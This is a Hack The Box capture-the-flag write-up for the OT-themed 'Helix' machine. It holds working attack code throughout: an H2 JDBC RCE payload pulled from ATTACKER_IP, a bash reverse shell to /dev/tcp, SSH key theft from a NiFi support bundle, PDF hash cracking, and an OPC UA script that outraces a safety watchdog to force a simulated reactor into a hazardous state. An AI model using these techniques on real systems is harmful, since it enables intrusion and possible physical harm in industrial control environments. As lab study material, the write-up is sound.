# Hack The Box — Helix Writeup

**Difficulty:** Hard
**Category:** Linux / ICS / OT Security
**Tags:** NiFi, OPC UA, JDBC RCE, H2 Database, Industrial Control Systems

---

## Overview

Helix is an industrial-themed Linux machine that simulates an Operational Technology (OT) environment. The attack chain involves exploiting Apache NiFi's JDBC processor for Remote Code Execution, pivoting through credentials recovered from a NiFi support bundle, and finally abusing an OPC UA industrial protocol server to manipulate a simulated reactor's state — triggering a privileged maintenance window that grants root access.

---

## Enumeration

### Port Scan

Start with a full TCP port scan:

```bash
nmap -sC -sV -p- --min-rate 5000 -o nmap/full.txt <TARGET_IP>
```

Key open ports discovered:
- **22** — SSH
- **80** — HTTP (Apache)
- **4840** — OPC UA (industrial protocol)
- **8081** — Reactor HMI (internal)
- **8443 / 8080** — Apache NiFi

### Vhost Discovery

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
     -u http://<TARGET_IP> \
     -H "Host: FUZZ.helix.htb" \
     -fc 302,404
```

Discovered vhost: **`flow.helix.htb`**

Add to `/etc/hosts`:
```
<TARGET_IP>  helix.htb flow.helix.htb
```

---

## Foothold — Apache NiFi JDBC RCE

### NiFi Fingerprint

Navigating to `http://flow.helix.htb/nifi` reveals **Apache NiFi 1.21.0** — an open-source data pipeline tool. NiFi's API allows unauthenticated (or weakly authenticated) manipulation of processors.

### H2 JDBC RCE

NiFi's flow contained a `HikariCPConnectionPool` controller service using an **H2 in-memory database**. H2 supports arbitrary Java execution via its `INIT` parameter:

```
jdbc:h2:mem:tempdb;TRACE_LEVEL_SYSTEM_OUT=3;INIT=RUNSCRIPT FROM 'http://<ATTACKER_IP>:8000/rce.sql'
```

Create the malicious SQL payload (`rce.sql`):

```sql
CREATE ALIAS IF NOT EXISTS EXEC AS $$
  String exec(String cmd) throws Exception {
    Runtime rt = Runtime.getRuntime();
    String[] commands = {"/bin/bash", "-c", cmd};
    Process proc = rt.exec(commands);
    return "done";
  }
$$;
CALL EXEC('bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1');
```

Serve it and catch the shell:

```bash
# Terminal 1
python3 -m http.server 8000

# Terminal 2
nc -lvnp 4444
```

Trigger the NiFi processor via the API to execute the payload. A reverse shell arrives as **`nifi`**.

---

## Lateral Movement — operator

### Recover SSH Key from NiFi Support Bundle

NiFi support bundles contain diagnostic data including configuration and credentials. Generate or locate one:

```bash
find /opt/nifi-1.21.0 -name "*.zip" -o -name "*.bundle" 2>/dev/null
find /opt/nifi-1.21.0 -name "*.key" -o -name "id_rsa" 2>/dev/null
```

Inside the bundle, recover the **operator user's SSH private key**.

### SSH as operator

```bash
chmod 600 operator_id_rsa
ssh -i operator_id_rsa operator@<TARGET_IP>
```

---

## User Flag

```bash
cat ~/user.txt
```

---

## Privilege Escalation — Root via OPC UA + Maintenance Window

### Reading Operator Files

In the operator's home directory, there are two files of interest:
- A **PNG** image (contains visual hints about the reactor system)
- A **password-protected PDF** (contains the maintenance procedure)

Crack the PDF password:

```bash
pdf2john protected.pdf > pdf.hash
john pdf.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

The decrypted PDF reveals:
- The **OPC UA endpoint**: `opc.tcp://127.0.0.1:4840/helix/`
- The **maintenance procedure**: set `Mode = MAINTENANCE` while reactor is in a hazardous state

### Reactor HMI (Port 8081)

```bash
curl -s http://127.0.0.1:8081
```

The HMI panel reveals reactor state and the maintenance window condition:

> *"This window is granted by the safety controller only when a hazardous test condition is detected (e.g., Temp ≥ 295°C or Pressure ≥ 73 bar) while still below trip."*

### Enumerate OPC UA Nodes

Install the async OPC UA client:

```bash
pip3 install asyncua
```

Browse all nodes:

```python
import asyncio
from asyncua import Client

async def browse():
    async with Client("opc.tcp://127.0.0.1:4840/helix/") as c:
        node = c.get_node("ns=2;i=1")

        async def recurse(node, indent=0):
            try:
                name = await node.read_browse_name()
                nid = node.nodeid
                try:
                    val = await node.read_value()
                except:
                    val = "(not readable)"
                print(" " * indent + f"{name.Name}  [{nid}]  = {val}")
                for child in await node.get_children():
                    await recurse(child, indent + 2)
            except:
                pass
        await recurse(node)

asyncio.run(browse())
```

Discovered node map:

| Node Name          | NodeId    | Value   |
|--------------------|-----------|---------|
| TemperatureRaw     | ns=2;i=3  | ~283°C  |
| Temperature        | ns=2;i=4  | ~283°C  |
| Pressure           | ns=2;i=5  | ~69 bar |
| CalibrationOffset  | ns=2;i=6  | 0.0     |
| RodsInserted       | ns=2;i=8  | False   |
| EmergencyCooling   | ns=2;i=9  | False   |
| TripActive         | ns=2;i=10 | False   |
| Mode               | ns=2;i=12 | NORMAL  |
| TestOverride       | ns=2;i=13 | False   |
| ResetTrip          | ns=2;i=14 | False   |

### Triggering the Maintenance Window

The safety controller requires all of these simultaneously:
- `Mode = MAINTENANCE`
- `Temperature ≥ 295°C` (achieved via `CalibrationOffset`)
- `TestOverride = True`
- `TripActive = False`

A watchdog process continuously resets `CalibrationOffset` and `TestOverride`. The solution is to **spam all writes in a tight loop** faster than the watchdog can reset them:

```python
import asyncio
from asyncua import Client, ua

async def spam_all():
    async with Client("opc.tcp://127.0.0.1:4840/helix/") as c:
        mode_node   = c.get_node("ns=2;i=12")
        offset_node = c.get_node("ns=2;i=6")
        test_node   = c.get_node("ns=2;i=13")
        temp_node   = c.get_node("ns=2;i=4")
        trip_node   = c.get_node("ns=2;i=10")

        print("Spamming all conditions... watch HMI!")
        i = 0
        while True:
            try:
                await mode_node.write_value(ua.DataValue(ua.Variant("MAINTENANCE", ua.VariantType.String)))
                await offset_node.write_value(ua.DataValue(ua.Variant(15.0, ua.VariantType.Double)))
                await test_node.write_value(ua.DataValue(ua.Variant(True, ua.VariantType.Boolean)))

                temp = await temp_node.read_value()
                trip = await trip_node.read_value()
                i += 1
                print(f"[{i}] Temp={temp:.1f}°C  Trip={trip}", end="\r")

                if trip:
                    print("\n[!] Trip fired! Backing off...")
                    await offset_node.write_value(ua.DataValue(ua.Variant(0.0, ua.VariantType.Double)))

            except Exception as e:
                print(f"\nError: {e}")

            await asyncio.sleep(0.1)

asyncio.run(spam_all())
```

Monitor the HMI in a second terminal:

```bash
watch -n1 'curl -s http://127.0.0.1:8081 | grep -A8 "Maintenance Window"'
```

Wait for the window status to flip to **OPEN**.

### Root Shell via helix-maint-console

Once the maintenance window is open:

```bash
sudo helix-maint-console
```

Output:
```
[+] Privileged maintenance access granted
[!] Window expires in 77 seconds
[!] Session will be terminated automatically
root@helix:/home/operator#
```

### Root Flag

```bash
cat /root/root.txt
```

---

## Attack Chain Summary

```
Port Scan & Vhost Discovery
        ↓
flow.helix.htb → Apache NiFi 1.21.0
        ↓
H2 JDBC RCE via NiFi ExecuteSQL / HikariCPConnectionPool
        ↓
Shell as nifi
        ↓
Recover operator SSH key from NiFi support bundle
        ↓
SSH as operator → user.txt
        ↓
Crack password-protected PDF → OPC UA maintenance procedure
        ↓
Enumerate OPC UA nodes (ns=2;i=1..14)
        ↓
Spam-write Mode=MAINTENANCE + CalibrationOffset + TestOverride
        ↓
Safety controller opens maintenance window
        ↓
sudo helix-maint-console → root shell → root.txt
```

---

## Key Takeaways

- **Apache NiFi** is a dangerous tool when exposed — its JDBC processors can execute arbitrary Java via H2's INIT parameter.
- **OPC UA** is a real industrial protocol used in SCADA/ICS environments. Understanding its node structure is essential for OT security assessments.
- **Watchdog processes** in ICS environments actively restore safe states — race conditions against them are a realistic attack vector.
- Always read **operator documentation** carefully — the PDF contained the exact procedure needed for privilege escalation.
